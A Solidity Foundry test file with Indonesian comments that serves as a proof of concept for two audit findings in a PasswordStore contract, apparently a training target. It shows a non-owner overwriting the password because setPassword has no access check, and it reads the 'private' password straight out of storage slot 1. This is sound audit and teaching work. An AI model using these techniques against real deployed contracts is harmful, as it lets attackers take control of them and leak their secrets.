// SPDX-License-Identifier: MIT
pragma solidity 0.8.18;

import {Test, console} from "forge-std/Test.sol";
import {PasswordStore} from "../src/PasswordStore.sol";

/// @notice PoC mandiri Flight 0 — ditulis dari pembacaan src/PasswordStore.sol.
/// @notice F-PS-01: setPassword() tanpa access control | F-PS-02: password terbaca dari storage.
contract PoCPasswordStore is Test {
    PasswordStore public passwordStore;
    address public owner;
    address public attacker = address(1);

    function setUp() public {
        passwordStore = new PasswordStore();
        owner = address(this); // deployer langsung = s_owner (bukan msg.sender setUp)
    }

    /// @notice F-PS-01 (High): docstring + README bilang hanya owner yang boleh
    /// @notice set password, tapi setPassword() tidak memeriksa msg.sender sama sekali.
    /// @notice Non-owner menimpa password; owner kemudian membaca nilai penyerang.
    function testPoCNonOwnerCanOverwritePassword() public {
        vm.prank(owner);
        passwordStore.setPassword("myNewPassword");
        vm.prank(owner);
        assertEq(passwordStore.getPassword(), "myNewPassword");

        // Penyerang (bukan owner) menimpa tanpa revert.
        vm.prank(attacker);
        passwordStore.setPassword("pwned-by-attacker");

        vm.prank(owner);
        string memory afterAttack = passwordStore.getPassword();
        console.log("Password after attacker overwrite:", afterAttack);
        assertEq(afterAttack, "pwned-by-attacker");
    }

    /// @notice F-PS-02 (High): `private` bukan rahasia — semua storage on-chain publik.
    /// @notice Slot 0 = s_owner, slot 1 = s_password (string pendek, inline:
    /// @notice byte terakhir = panjang*2, data di byte awal slot).
    /// @notice vm.load di sini memodelkan eth_getStorageAt, yang bisa dipanggil siapa saja.
    function testPoCPasswordReadableFromStorageByAnyone() public {
        vm.prank(owner);
        passwordStore.setPassword("myNewPassword");

        // TIDAK memanggil getPassword() dan TIDAK menjadi owner — baca storage mentah.
        bytes32 raw = vm.load(address(passwordStore), bytes32(uint256(1)));
        uint256 len = uint256(uint8(raw[31])) / 2; // byte terakhir slot = length * 2
        bytes memory leaked = new bytes(len);
        for (uint256 i = 0; i < len; i++) {
            leaked[i] = raw[i];
        }
        console.log("Password leaked from storage slot 1:", string(leaked));
        assertEq(string(leaked), "myNewPassword");

        // Sanity: non-owner tetap TIDAK BISA memakai getPassword() — jalur resminya tertutup,
        // tapi passwordnya sudah bocor lewat storage.
        vm.prank(attacker);
        vm.expectRevert(PasswordStore.PasswordStore__NotOwner.selector);
        passwordStore.getPassword();
    }
}
